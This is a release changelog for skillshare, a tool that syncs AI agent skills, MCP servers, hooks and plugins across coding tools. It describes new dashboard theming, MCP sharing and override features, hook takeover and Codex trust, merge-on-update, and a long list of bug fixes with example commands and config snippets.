- **Take over several conflicting hooks at once** — when several hooks already existed in native files that skillshare did not own, for example after restoring `config.yaml` on a new machine, they could only be taken over one at a time, and the sync stayed blocked while any other hook conflicted, so each attempt was refused. `skillshare hooks sync` now takes several names with `--replace` and takes them over together; conflicts you did not name still block the sync, and the conflict hint prints one command naming every conflicting hook. In the dashboard's sync preview, **Take over native hooks** on a conflicting row adds that hook, and **Take over the conflicting native hooks** adds every one that can be taken over, for a single sync. See [Projects, conflicts and recovery](https://skillshare.runkids.cc/docs/reference/commands/hooks#projects-conflicts-and-recovery). Thanks to @bowd for the report and the dashboard fix. Refs: #1081, #1087, #1090, #1091.
  ```bash
  skillshare hooks sync check lint --replace --dry-run
  ```
- **Glass, more tints and finer control in the custom theme** — the theme editor under **Settings → Appearance** adds:
  - **Glass**: **Floating** frosts menus and the sticky toolbar, **Everywhere** turns cards, lists, the sidebar, dialogs and controls into translucent panes over soft light behind the page, and **Solid** keeps them opaque. With your system's Reduce transparency setting on, everything turns solid.
  - Six more background tints: Peach, Mauve, Sky, Teal, Mint and Olive.
  - On a Clean base: **Texture** (a dot grid behind the page), **Depth** (flat, default or lifted cards), **Borders** and **Icons** (outline and stroke weight).
  - **Sharp** and **Round** corners now reach menus, dialogs, segmented controls, fields, tables and filter chips, not only cards and buttons.

  Existing themes and presets look the same until you change one of these options. See [Theme System](https://skillshare.runkids.cc/docs/reference/commands/ui#theme-system).
- **View an Agent's MCP file and your extensions in the dashboard** — with the dashboard running in WSL cut off from Windows, **Open folder** and **Open in editor** had nothing to open. **View file** beside each Agent's MCP file, on the **MCP** page and in a project's **MCP** tab, now shows it in the page, read only, and **View files** under **Settings → Extensions** does the same for the extensions folder. Because an MCP file can hold tokens, **View file** appears only when the browser runs on the dashboard's machine, like the open buttons; a file over 1 MB is not shown. Thanks to @WslzGmzs for the report. Refs: #1053, #1071.
- **Install options in view** — the install dialog's folder, branch, name, force and skip-audit options were behind an **Advanced** toggle. They now show directly under the source.
- **Smoother dashboard motion** — list groups animate as they collapse and open, and in the Clean style the tab underline slides to the selected tab, also from page to page in **Settings** and **Audit**.

### Bug Fixes

- **Skills that share a name both sync** — with `target_naming` set to `standard` or `prefixed`, two skills that resolved to the same name in a target were both skipped, and sync then pruned the entry one of them used to have, so adding a second skill with a common name removed the first one from every tool without an error. Now a skill at the top of the source keeps the name and the others sync under their full path names. `sync`, `diff`, `doctor`, `status` and the dashboard report the shared name with both paths, so you can rename one if a tool loads skills by name, and when the other skill leaves or is renamed, the remaining one takes the name back. Thanks to @jamesbraza for the request. Refs: #964, #1079.
- **A target folder that is another tool's link is handled like sync handles it** — when a skills target folder is a dotfiles manager's link to a directory, sync keeps the link and syncs into the directory behind it, but `diff` reported "Symlink points to different location" right after a successful sync. Other commands made their own call: `target remove` replaced your link with a copy of the source in global mode, backup skipped the folder and restore deleted the link, and `target list` ignored the global `mode:` setting. They now all treat the folder as sync does. Thanks to @jeanmonet for the report. Refs: #1070, #1072.
- **Imported code and Copilot hooks no longer load twice** — importing a Pi, Oh My Pi, Amp or OpenCode extension file, or a Copilot `.json` hook, from the target folder wrote `skillshare-NAME` next to the original without taking it over, so both loaded after sync and the next import offered the original again as `NAME-2`. Import now takes the original over: sync writes `skillshare-NAME` and retires the original after a backup, which `hooks restore` can bring back. Importing with `--file` leaves the supplied file in place. Thanks to @bowd. Refs: #1088.
- **Review is offered only for hooks import can read** — `hooks list` and the dashboard put every unowned native source in one "not managed" list, including five that import never reads: Codex inline `[hooks]` tables, OMP's `hooks/pre` and `hooks/post`, Droid's legacy `hooks/hooks.json`, Claude's `settings.local.json` in a project, and Git config. When only those were left, **Review** opened an empty import dialog and the notice never cleared. They now show as `left as is`, carry `"importable": false` in `--json`, and have no Review button. Refs: #1085, #1089.
- **Codex hook trust is no longer listed as a hook** — the trust fingerprints Codex keeps under `[hooks.state]` in `config.toml`, which `hooks sync --trust` also writes, showed up as an unmanaged Codex hook named `state` that import could not find. Thanks to @bowd. Refs: #1084.
- **Imported hooks get meaningful names** — importing hooks that run a script through an interpreter, such as `python3 tool.py`, or through a shared dispatcher, such as `hyp hook <agent> <event>`, suggested names like `python3-2` and `hyp-3` across unrelated targets. The dashboard now names them after the script, or `<target>-<event>` when several hooks share one script or dispatcher. Thanks to @bowd. Refs: #1086.
- **Update all updates only what needs it** — the dashboard's **Update all** sent every installed item, including the ones the last check found up to date, so one new version meant fetching the whole list again. It now leaves out up-to-date items and skills deleted upstream, which wait for **Prune**; unchecked, failed and locally edited items are still included, and the button is disabled when nothing is left to update.
- **Frosted menus keep their blur** — in Chrome and Edge, the released dashboard's menus, shortcut hint and sticky toolbar lost their blur, so text behind them showed through sharply.
- **Custom theme colors** — switches, the active tab underline, picked options, progress bars and the in-progress status dot now follow the theme's primary color, as checkboxes already did, and a selected row in a dark custom theme is no longer a large saturated block. The theme editor's pinned preview no longer makes scrolling stutter, and its controls stay clear of round corners.
- **Dashboard details** — the **Targets** list columns line up with their headers, the in-sync targets list on the **Sync** page animates, a cut-off line shows its full text in the dashboard's own tooltip instead of the browser's, and plugin logos sit on a neutral tile so they stay visible in dark mode.

## [0.33.0] - 2026-11-26

### New Features

- **Design your own dashboard theme** — the dashboard had two fixed styles, so there was no way to make it your own. **Settings → Appearance** now has a third style, **Custom**, with a theme editor. Start from one of 14 presets (ten on Clean, four on Playful), or choose the base style, accent color, background tint, corners and font yourself; **Advanced** adds a separate link color and, on a Clean base, the layout, heading and button styles. Dark mode colors are derived from the accent unless you set your own dark accent. Every text color is adjusted until it reads at 4.5:1 or better on the surfaces it sits on, and the editor says when it changed a color you picked. A preview stays in view while you edit and briefly highlights the part each change affects. **Share** exports the theme as a small JSON file, imports one, or copies a link that opens **Settings → Appearance** with the theme offered to apply. The font changes Latin letters and numbers; when the interface is in Chinese, Japanese or Korean, a switch also applies the matching Noto Sans to that text. Fonts other than System load from Google Fonts. The theme is kept in this browser, and a URL can pick the style and mode. See [Theme System](https://skillshare.runkids.cc/docs/reference/commands/ui#theme-system). Thanks to @WslzGmzs for the request. Refs: #1028, #1066.
  ```text
  http://localhost:19420/?style=custom&mode=dark
  ```
- **Calmer Playful, inset Clean** — Playful uses a quieter palette (a terracotta primary and softer pastels), thinner borders, softer shadows and a reworked dark mode. At desktop width, Clean now sits on an inset panel, and the browser's theme color follows the page edge. The **General**, **Appearance** and **Files** settings tabs now fill the page width like the other tabs. Refs: #1066.
- **Trust a project's Codex hooks** — `hooks sync --trust` worked in global mode only, so the hooks Skillshare wrote into a checkout had to be trusted one by one in Codex's `/hooks`. `skillshare hooks sync -p --trust` now lists the hooks Skillshare owns in this checkout with their commands and, after you confirm, records trust in each Codex home that verifies them, account homes included. Trust is written to each user's Codex home, never to the checkout, and each home must already trust the folder in Codex. A home that cannot verify every owned command is skipped, to be reviewed in its own `/hooks`; when other homes were updated, the command reports partial completion and exits non-zero, and `--json` gives the reason in `codexTrustError` and the `home` of each verified hook. The dashboard's **Hooks** page offers the same action in project mode. See [Codex trust](https://skillshare.runkids.cc/docs/reference/commands/hooks#codex-trust). Refs: #1067.
  ```bash
  skillshare hooks sync -p --trust
  ```
- **MiniMax Code is a built-in target** — `minimax-code` syncs skills to `~/.minimax/skills`, or `.minimax/skills` in a project, and `init` detects it. MiniMax Code also reads the Claude, Codex and `.agents` skills folders, so skills synced to both are reported as overlaps. See [Supported Targets](https://skillshare.runkids.cc/docs/reference/targets/supported-targets#target-minimax-code). Thanks to @SaladDay for the request and the contribution. Refs: #1061, #1062.
  ```bash
  skillshare init --targets minimax-code
  ```

### Bug Fixes

- **The MCP and Plugins rails scroll with the page** — the right-hand rail on the **MCP** and **Plugins** pages scrolled inside its own box, so on a short window the **Agents** list shrank to a few rows, or to none with many servers, and the page itself could not scroll. The rail now scrolls with the page, so every Agent can be reached. Thanks to @WslzGmzs. Refs: #1053, #1064.
- **Open folder works under WSL when C: is not mounted at `/mnt/c`** — under WSL, **Open folder**, **Open in editor** and **Open directory** under **Settings → Extensions** failed with `xdg-open` exit status 3 when `/etc/wsl.conf` mounts drives somewhere other than `/mnt` and leaves Windows folders off `PATH`, for example with `root = /` and `appendWindowsPath = false`. skillshare now asks `wslpath` where `C:` is and opens File Explorer from there. If a WSL kernel still has no `explorer.exe` within reach, the error says so, which points to Windows interop being off or skillshare running in a container. Thanks to @WslzGmzs. Refs: #1053, #1065.
- **The Context page tabs sit at the top right** — the **Skills** and **MCP** tabs on the **Context** page now sit at the top right with the tab's picker under them, and no longer move when you switch tabs. On a narrow window the picker wraps under the tabs instead of overflowing the page.

## [0.32.1] - 2026-11-26

### New Features

- **See project overrides in the shared server dialog, and open a project's MCP tab** — after **Edit** on a shared MCP server, the dialog's project list showed only ticks, so you had to expand the server's row on the MCP page to see which projects change it. The list now shows the same status as that row: each project's override (such as `Pi: direct`), the Pi exposure it inherits or **In use**, and **Has its own** with the name when a project defines its own server of that name. An arrow on each listed project, in the dialog and in the expanded row, opens that project's **MCP** tab; it waits until unsaved ticks and dialog fields are saved or discarded. **Loads in** is now a switch between **Every project** and **Chosen projects** (formerly **Only projects that turn it on**). See [Share a server with chosen projects](https://skillshare.runkids.cc/docs/reference/commands/mcp#share-a-server-with-chosen-projects). Thanks to @chung1912 for the request. Refs: #1007, #1057.

### Bug Fixes

- **Pasted MCP JSON can keep its Agent-specific fields** — pasting a Claude Code snippet with `"alwaysLoad": true` into **Add server → Paste configuration** dropped `alwaysLoad`, because a paste could not say which Agent it came from. For JSON, the paste tab now has a **From** picker. Choose the Agent and its native fields go under `options.<agent>`, as with `mcp import --from <agent>`, and sync writes them to that Agent only. Left at **Any Agent**, the fields are still left out, and the warning now says to pick the Agent under **From**; the CLI warning says to import with `--from <agent>`. When the chosen Agent's format cannot read the snippet, the dialog says so and **Add server** stays disabled. See [Other Agent settings](https://skillshare.runkids.cc/docs/reference/commands/mcp#agent-options). Thanks to @WslzGmzs. Refs: #1049, #1058.
- **`upgrade` and `version` recognize pixi installs** — `upgrade` treated a skillshare installed with pixi from prefix.dev's `github-releases` channel as a direct download and replaced the binary pixi manages, and gave the PyPI package `skillshare-cli` installed with pixi a `pip` command its environment does not have. It now leaves the binary alone and prints pixi's command: `pixi global update skillshare` for a global install, `pixi upgrade skillshare` in a project, or `pixi upgrade skillshare-cli` for the PyPI package. If you installed it under another global environment name, use that name. The dashboard's upgrade button and `version` say the same. See [pixi Users](https://skillshare.runkids.cc/docs/reference/commands/upgrade#pixi-users). Thanks to @ndeybach. Refs: #1032, #1056.
- **Open folder and Open in editor work under WSL** — with the dashboard running in WSL and viewed from a Windows browser, **Open folder** and **Open in editor** did nothing, yet the toasts said "Opened folder" or "Opened in nano". Under WSL, folders now open in File Explorer, a file with no GUI editor opens in the Windows program associated with it, and `skillshare ui` opens the browser through Windows. On every platform, **Open in editor** now skips terminal editors such as nano or vim in `$VISUAL` or `$EDITOR`, since the dashboard has no terminal to show them in, and reports an error when no GUI editor is found. On Linux, a folder that `xdg-open` fails to open is reported as an error instead of "Opened". Thanks to @WslzGmzs. Refs: #1053, #1055.
- **Open on GitHub opens the default branch by name** — for a skill or agent installed without a branch, **Open on GitHub** opened `tree/HEAD/...`, which GitHub resolves to a commit, so the branch picker showed a commit hash and every link from there stayed on that commit. An update check now also reads the remote's default branch, with nothing extra downloaded, and the link and the preview's history link open it by name, such as `tree/main/...`. Before any check, the link still opens `HEAD`. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @WslzGmzs. Refs: #1025, #1059.
- **The Plugins page reuses recent update checks** — returning to **Plugins** ran the update check again. Checks completed in the last two minutes are now reused, and older results stay visible while a new check runs. The refresh button in **Tools**, or a change to plugin configuration, checks again right away. See [Manage plugins across tools](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-plugins). Refs: #1060.
- **The Context page header takes less room** — the **Skills** and **MCP** tabs now sit beside the page title, with the tab's target or Agent picker (and **Check live** on MCP) on the same row, and the tab's description below it.

## [0.32.0] - 2026-11-26

### New Features

- **Merge upstream changes into a skill or agent you edited** — a skill or agent edited after install could only be skipped or overwritten by `update`, so you chose between your edits and upstream's. `update <name> --merge`, `update --all --merge`, `update --group <name> --merge` and `update agents <name> --merge` now rebuild the installed version from its recorded commit and run a 3-way merge per file. A file only you changed keeps your version, a file only upstream changed takes upstream's, and a file both changed is merged line by line. When both sides changed the same lines, one side deleted a file the other changed, or both changed a binary file, nothing is written, `update` lists the conflicting files and exits with an error; `--all` lists them under **Not merged**. After a clean merge the skill stays modified, so the next `update --merge` merges from the new version. `--merge` with `--force` is an error, and tracked repositories are not affected. `check` adds an `update ... --merge` hint to a modified skill whose upstream also changed, and `--json` sets `upstream_changed` (`upstreamChanged` for agents). In the dashboard, **View changes** offers **Merge** beside **Force overwrite local edits**. A skill that `install --all` laid out as `SKILL.md` alone, or without its nested skills, was reinstalled as the whole repository by `update`, so `--merge` refused it; `update` now keeps that layout. See [Merging upstream changes](https://skillshare.runkids.cc/docs/reference/commands/update#merging-upstream-changes). Thanks to @cazador481 for the request. Refs: #890, #1018, #1019, #1021.
  ```text
  $ skillshare update my-skill --merge
  ✓ Update    my-skill · merged local changes · from github.com/team/skills/my-skill
  ```
- **Override a shared MCP server in one project** — a shared server (`global: false`) had one set of settings for every project that uses it, so changing it for one project meant copying the connection into a project server. A project root can now list `overrides` for a shared server it uses. `targets` and `tools` replace the server's, `piOptions` and `options` are merged key by key, and `targets: []` keeps the server out of that root. The connection (`command`, `args`, `url`, `headers`, `env`) cannot be overridden. Turning the server off for that root, removing it or making it global drops the override in the same save. On the **MCP** page, a shared server's row counts its overrides and shows what each changes, and a pencil opens the **Override** dialog; a project's **MCP** tab tags the server **Overridden**. See [Change a shared server in one project](https://skillshare.runkids.cc/docs/reference/commands/mcp#override-a-shared-server). Refs: #1007, #1010, #1011.
  ```yaml
  mcp:
    targets: [pi]
    servers:
      internal-docs:
        global: false
        url: https://docs.example.com/mcp
        piOptions: {exposure: codemode}
    projects:
      ~/work/project01:
        use: [internal-docs]
      ~/work/project02:
        use: [internal-docs]
        overrides:
          internal-docs:
            piOptions: {exposure: direct}   # project02 only
  ```
- **The MCP page separates global servers from project-only ones** — the page listed every server together, so you could not tell which loaded everywhere. Once a server has `global: false`, the list splits into **Global** and **Only in chosen projects**, and the row badge shows only the project count, such as **2 projects**. With no such server the page stays one list. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Refs: #1006, #1008.
- **Pick a shared server's projects from the MCP page** — choosing the projects that use a shared server meant editing `mcp.projects` by hand. Expanding the server's row, or choosing **Only projects that turn it on** in the server dialog, lists the project folders as ticks marked **In use**, **Will be added** or **Will be removed**, with **Add folder…** for one not listed yet. One **Save** writes every change under one revision, so the config never holds half of it. See [Share a server with chosen projects](https://skillshare.runkids.cc/docs/reference/commands/mcp#share-a-server-with-chosen-projects). Refs: #1006, #1009.
- **See what MCP tool definitions cost in context** — an Agent loads every MCP tool's name, description and input schema before you type, but `analyze` only measured skills, so a few large servers could cost tens of thousands of tokens unseen. `mcp check --live` now estimates each server's tools (`~N tokens`, and `live.toolTokens` in `--json`), and `analyze`, `sync mcp` and `sync --all` add the counts per MCP target. A server no live check has counted is listed as not counted, never as 0, and totals are an upper bound because tool policies are not applied. `context_budget.warn_mcp_tool_tokens` sets the warning level (default 30000, `0` turns it off). See [MCP tool definitions](https://skillshare.runkids.cc/docs/reference/commands/analyze#mcp-tool-definitions). Refs: #1012.
  ```text
  MCP tool definitions (upper bound)  claude ~6.8K · codex ~5.7K

  ! claude: MCP tool definitions are ~6,750 tokens (budget: 5,000)
     Largest: github ~3,276, playwright ~1,932, sentry ~1,092
  ```
- **A Context page in the dashboard** — skill token costs lived in a tab under Skills, with no view of MCP. The new **Context** page, under **Maintain**, has a **Skills** tab (the former Skills **Analyze** tab) and an **MCP** tab with an Agent selector, tokens against budget, a bar per server and **Check live**. `/analyze` and `/skills?tab=analyze` redirect to it. The **Sync** page warns about each MCP target over budget, and the **MCP** page has a **Context cost** card. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Refs: #1012.
- **A lint rule for long skills, and Clean as the default dashboard style** — a `SKILL.md` body over 500 lines is now flagged by the new `body-too-long` rule. A browser with no saved dashboard style now opens in Clean instead of Playful; a saved choice is kept. Refs: #1012.
- **Search, filter and preview pending updates in the dashboard** — with many installed skills, the **Updates** tab was one long list, and you could not see what an update would change before running it. The tab now has a search box that takes text or a glob such as `pr-*` (plain text also matches sources) and **Source**, **Status** and **Folder** filters. Up-to-date rows fold behind **Show N up to date**, a failed check says why under the row's name, and **Preview** shows what an update from a Git source brings in before you run it. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @WslzGmzs for the request. Refs: #1025, #1033.
- **Select a whole group from its heading** — the Skills and Agents pages could select everything from the list header, but not one folder or tracked repo at a time. Each group heading, by source or by folder, now has a checkbox that adds or removes every skill in the group matching the search and filters, including later pages and collapsed rows, and keeps what is selected in other groups. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @WslzGmzs for the request. Refs: #1014, #1017.
- **`upgrade` and `version` recognize installs from PyPI** — a binary that uv, pipx or pip installed has a record of its version, so replacing it would make the record wrong. `skillshare upgrade` now leaves such a binary alone, checks PyPI for the latest version, and prints your installer's command: `uv tool upgrade skillshare-cli`, `pipx upgrade skillshare-cli`, `pip install --upgrade skillshare-cli`, `uv pip install --upgrade skillshare-cli` in a uv venv without pip, or `uvx --from skillshare-cli@latest skillshare`. The dashboard's upgrade button and `version` say the same. See [PyPI Users](https://skillshare.runkids.cc/docs/reference/commands/upgrade#pypi-users). Thanks to @vivekkushalch. Refs: #236, #1026, #1032.

### Bug Fixes

- **MCP import keeps Agent-specific fields** — `mcp import --from <agent>` dropped native per-server fields with no portable form, such as Claude Code's `alwaysLoad: true`, with the warning `Agent-specific field not imported`, so the next sync rewrote the entry without them. They now go under the server's `options.<agent>`, which sync writes back to that Agent only. A field that may hold a credential (its name, or a name inside it, such as `auth` or `key`), one `options` cannot hold, or any field of a file imported without `--from` is still left out with the warning. See [Other Agent settings](https://skillshare.runkids.cc/docs/reference/commands/mcp#agent-options). Thanks to @WslzGmzs. Refs: #1049, #1052.
- **The Skills and Agents pages remember their grouping** — the grouping chosen under **Group and sort** reset to the default each time you left the page. It is now saved with the page's other filters. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @WslzGmzs. Refs: #1050.
- **Dashboard installs no longer drop on slow networks** — installing from the URL tab sent two requests that ran past the server's 30-second write limit on a slow network, so the dashboard showed "Server connection lost" while the install finished on disk. Install, update, check and upgrade requests now get 10 minutes. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @WslzGmzs. Refs: #1020, #1022.
- **Dashboard installs reuse the listing's clone** — listing a repository's skills cloned it, and installing the ones you picked cloned it again, so a slow network meant two downloads. The listing now keeps its clone for 10 minutes and the install copies from it; with no matching clone, it clones as before. Refs: #1023, #1024.
- **The built-in skill is found in a folder, and shown when disabled** — after the dashboard moved the `skillshare` skill into a folder, the **Versions** card said **Not installed**, and `upgrade --skill` installed a second copy. `status`, `doctor`, `upgrade --skill` and `init` now find the skill wherever it is, and uninstalling, moving or restoring it refreshes the card. A skill that `.skillignore` disables shows **Disabled** in the card, `doctor` and `status` instead of "Up to date". See [`status`](https://skillshare.runkids.cc/docs/reference/commands/status). Thanks to @WslzGmzs. Refs: #1027, #1031.
- **Install an agent from its file path** — `skillshare install github.com/user/repo/agents/tutor.md` wrote the file into a directory and recorded the source as `.../tutor.md/tutor.md`, so `update` and `check` could not use it. It now installs that one agent and records a source they can use. See [`install`](https://skillshare.runkids.cc/docs/reference/commands/install#agent-support). Thanks to @raphaelbahat. Refs: #1013, #1016.
- **`install --force` keeps the skill when the reinstall fails, and failed agent installs exit non-zero** — `--force` removed the installed skill before installing the new one, so a failed or blocked reinstall left nothing. The old skill now stays unless the new one installs. An agent install that fails used to print the failure and exit 0; it now exits 1, and `--json` reports `error`. See [`install`](https://skillshare.runkids.cc/docs/reference/commands/install). Refs: #1039.
- **Skills that link to a file or folder in their repository install** — a skill with a link such as `refs -> ../../shared/refs` failed with `is a directory`, and a subfolder install such as `owner/repo/skills/demo` lost links to files elsewhere in the repository. Install now copies the linked file or folder, and a subfolder install falls back to a full clone when a link points outside the folder. A folder reached through a second link, or a link back into a folder being copied, stops with an error. See [`install`](https://skillshare.runkids.cc/docs/reference/commands/install#agent-support). Thanks to @NieZhuZhu. Refs: #1036, #1037, #1040, #1043, #1044.
- **Skills behind folder links are found, and checked by what they lead to** — a repository that publishes `.agents/skills/<name> -> ../../.skillshare/skills/<name>` reported "No skills or agents found", because discovery never entered a folder link. Discovery now follows folder links inside the repository, lists a skill reachable twice once under its direct path, and leaves `--track` installs alone, as `sync` does. `check` compares such a skill by the folder the link leads to, so an upstream commit elsewhere no longer marks it as updatable. See [`install`](https://skillshare.runkids.cc/docs/reference/commands/install#discovery-mode-browse-skills). Refs: #1046, #1048.
- **Tracked updates accept links that sparse checkout left dangling** — a root file such as `readme.md -> packages/next/README.md` in `vercel/next.js` points into a folder the sparse checkout leaves out, and the update was rejected as a scan error that `--force` cannot override. A link whose missing target stays inside the repository is now accepted; links that leave it are still refused. See [Tracked repositories](https://skillshare.runkids.cc/docs/understand/tracked-repositories). Thanks to @dev-seahouse. Refs: #1030, #1034.
- **An update that brings nothing new leaves metadata alone** — with `git_root: root`, reinstalling unchanged files still rewrote `installed_at`, and an upstream commit that left an agent's file alone made `check agents` report an update and rewrote its `version`. An unchanged reinstall now keeps the recorded entry, and an agent is compared by its file's hash when the commit differs, so the checkout stays clean. See [`check`](https://skillshare.runkids.cc/docs/reference/commands/check). Refs: #1041, #1045, #1047.
- **OpenCode plugin updates retry while OpenCode loads** — OpenCode answers `plugin update` with `Plugin is not configured` while it loads the plugins of a folder it has not used lately, so a scheduled update failed with a message about authentication. Skillshare now retries up to three times, three seconds apart, then names the OpenCode issue, and skips a package that OpenCode's settings no longer list. See [`plugin`](https://skillshare.runkids.cc/docs/reference/commands/plugin). Refs: #1003, #1004.
- **Links that leave a Git source are refused** — a symlink in a Git source that leads outside the repository or into its `.git` folder was followed or kept. Install and update from a Git source now stop with `<path> links outside the repository` and leave nothing from that repository or commit installed; a checkout that takes a new commit with such a link is rolled back. The check runs before the audit, so `--force` and `--skip-audit` do not override it. Links to other files or folders in the same repository keep working, and local folders are unchanged. See [install](https://skillshare.runkids.cc/docs/reference/commands/install).

## [0.31.0] - 2026-11-24

### New Features

- **Define an MCP server once and load it in chosen projects** — a server that only some projects need had to be copied into each `mcp.projects` folder, so changing it meant editing every copy. A server in `mcp.servers` can now set `global: false`: it is written to no Agent's global file, and each folder that lists it under `use` loads it. Editing it once updates every folder that uses it on the next sync. Removing it, or making it global again, also removes its name from every `use` list in the same save, and the preview names the projects it touches. Project configs (`-p`) refuse `global: false`, and a `use` name must be a `global: false` server. `skillshare mcp list` shows each shared server with the projects that use it. See [Share a server with chosen projects](https://skillshare.runkids.cc/docs/reference/commands/mcp#share-a-server-with-chosen-projects). Thanks to @chung1912 for the request. Refs: #976, #1001.
  ```yaml
  mcp:
    targets: [claude]
    servers:
      internal-docs:
        global: false          # loads in no project unless a folder uses it
        url: https://docs.example.com/mcp
    projects:
      ~/work/project01:
        use: [internal-docs]
      ~/work/project02:
        use: [internal-docs]
  ```
  In the dashboard, the **MCP** page sets where a server loads and lists the projects that use it. A project's **MCP** tab separates servers that are on in every project, **Opt-in servers** and servers defined only there. The project **Skills**, **Agents** and **Hooks** tabs and the target sync tab use the same layout, with the filters beside a preview that you can edit from a row, so long skill and rule lists stay readable. The button that turns off a server by name is now labeled **Turn off by name**, and Chinese text says MCP instead of a word for "server" that readers did not recognize.
- **Search the "From another project" picker, and see each shared server once** — with many projects, the picker was a long list, and a server that several projects have appeared once per project, so five projects with the same five servers gave twenty-five rows. The picker now has a search box. Servers with the same name and the same settings (targets aside, since a copy follows this project's Agents) are listed once, with every folder that has it and how many projects share it. Two servers with the same name but different settings stay separate. See [Set up MCP once for your Agents](https://skillshare.runkids.cc/docs/how-to/daily-tasks/sharing-mcp). Thanks to @chung1912 for the request. Refs: #976, #995.
- **See which version of a skill you have** — the only "Version" the dashboard showed was the commit a skill was installed from, so there was no way to tell which release of it you had. A skill or agent whose frontmatter sets `metadata.version` now shows it as a tag, such as `v1.2.0`, in the list, on its tile, in the tree view's details and on the **Updates** tab:
  ```yaml
  ---
  name: my-skill
  metadata:
    version: 1.2.0
  ---
  ```
  The detail page lists it as **Version**, above **Commit**, the row that used to be labeled "Version". Nothing new appears for a skill without the field, or for a tracked repo's row on **Updates**, which holds several skills. Saving in the skill editor also keeps an untouched decimal such as `version: 1.10` as written instead of turning it into `1.1`. See [`ui`](https://skillshare.runkids.cc/docs/reference/commands/ui). Thanks to @chung1912 for the request. Refs: #975, #979.

### Bug Fixes

- **`enable`, `disable` and the `list` TUI tell you when another rule overrides the change** — when a glob such as `draft-*`, a folder rule, a tracked repo's own `.skillignore` or a `!` rule in the `.local` file still decided a skill's state, the TUI flipped the row and the CLI printed success, while `sync` kept doing the opposite. After writing, skillshare now checks each skill or agent you named, reports the ones that did not change and names the file whose rule decides it. The command exits 1 and the log records `error` or `partial`; the TUI keeps the row and shows the reason, and the Herdr panel shows the same reason. Names also reach the item you mean: `group/inner` or `group__inner` picks that skill alone, an agent name typed without `.md` gets it, and `enable inner` now also removes the `group/inner` line that the TUI or dashboard wrote. Two gaps in this are closed too: `disable` no longer leaves a line behind when a `!` rule keeps the skill enabled, and the TUI and dashboard can turn a skill back on after `skillshare disable inner` wrote its folder name. See [`enable`](https://skillshare.runkids.cc/docs/reference/commands/enable#when-another-rule-decides). Refs: #989, #994.
- **Agents in a folder that `.agentignore` excludes are listed as disabled** — an agent disabled by a folder rule such as `archive/` vanished from `list` and the dashboard, so you could not see, enable, open or remove it. It is now listed as disabled. `sync`, `diff`, `check`, `audit`, `status` and `update` still skip those folders, as before. `uninstall agents reviewer` now prefers an active agent over a disabled copy with the same name, and `uninstall agents --all` skips disabled agents, as it already did for skills. Refs: #987.
- **A `name/` rule in `.skillignore` now applies to the skill's own folder** — the docs describe `name/` as a directory-only rule and a skill is a directory, but `sync`, `list`, `status`, `doctor` and the dashboard treated the folder as a file, so the rule did nothing while `diff` reported the skill as an orphan. With `plain/` in `.skillignore`, `plain` now stops syncing and the next `sync` prunes it from targets. A negation such as `!build/keep/` now re-enables a skill it should. Refs: #985.
- **`ignore:` negations work in copy-mode targets** — with `ignore:` in your config, a later `!` rule re-includes a path inside an ignored folder, but copy-mode `sync` skipped the whole folder, so `!docs/keep.md` after `docs/` never took effect and `diff` still said the target was in sync. Copy mode now copies what a `!` rule keeps, without creating empty folders. A copy made with a `!` rule such as `!.DS_Store` is also recognized as unedited when a target switches from copy to merge; before, it was kept as a local copy until `sync --force`. See [`ignore`](https://skillshare.runkids.cc/docs/reference/targets/configuration#ignore). Refs: #986, #993.
- **`diff` lists only the files `sync` copies** — for a copy-mode target, `diff --stat`, `--patch` and the diff TUI's file view showed files that `ignore:` or the default patterns keep out of the copy, such as `+ notes.md`, on every run, and showed a symlinked folder inside a skill as one entry instead of the files the copy makes from it. They now match what `sync` copies, and the "source changed" time of a copy-mode target counts only those files. Merge-mode targets are unchanged. Refs: #992, #994.
- **The project dashboard follows the project's `ignore:`** — `skillshare ui -p` did not reload the project's `ignore:` list, so the dashboard's sync copied files into copy-mode targets that `skillshare sync -p` leaves out, and its diff counted them. The dashboard now matches the CLI, and an edit to `ignore:` applies on the next request. Refs: #991.
- **`diff` and the Sync preview respect `.skillignore` negations inside ignored folders** — with rules such as `build/` and `!**/keep`, `sync` kept `build/keep`, but `diff` and the dashboard's Sync preview reported it as an orphan that would be pruned. A negation now keeps the folder in view whenever its pattern can match something inside it, so every command agrees. Nothing was deleted: `sync` itself never pruned the skill. Thanks to Wu Shuwen. Refs: #980.
- **The `list` TUI logs enable and disable** — pressing `t` changes `.skillignore` or `.agentignore` like `skillshare enable` and `disable` do, but wrote no log entry, so `skillshare log` showed nothing for an item the TUI turned off. The toggle now logs an `enable` or `disable` entry marked `via: tui`; a toggle that another rule blocks, or that fails to write, is logged as an error with the reason. A toggle that changed nothing writes no entry. See [`log`](https://skillshare.runkids.cc/docs/reference/commands/log). Refs: #990.
- **Frontmatter that the editor cannot locate is no longer buried under a new header** — some readers accept frontmatter that the writers could not find: an unclosed block, indented `---` lines, or a block below other text. Assigning targets in the dashboard or toggling manual invocation in `list` then put a new header on top, and every reader saw only that header, so the skill lost its name, description and other fields without a warning. Both now leave the file unchanged and say which layout to fix. A file with no frontmatter at all still gets a new header. The dashboard editor also no longer wraps a body-only save in an empty header. Refs: #988.
- **Audit no longer blocks skills for `root:` in code examples** — a lowercase `root:` property inside a Markdown code block, such as the options of an `IntersectionObserver` example, was reported as a CRITICAL prompt override and blocked the skill. It is now reported as HIGH, which warns at the default threshold and still blocks under the `strict` profile, when the value is a plain identifier, a member expression or a simple call. A `root:` line with a trailing comment, uppercase `ROOT:`, prose outside code blocks and anything else that does not match stays CRITICAL. See [Audit Engine](https://skillshare.runkids.cc/docs/understand/audit-engine). Thanks to @nathanvale. Refs: #999, #1000.
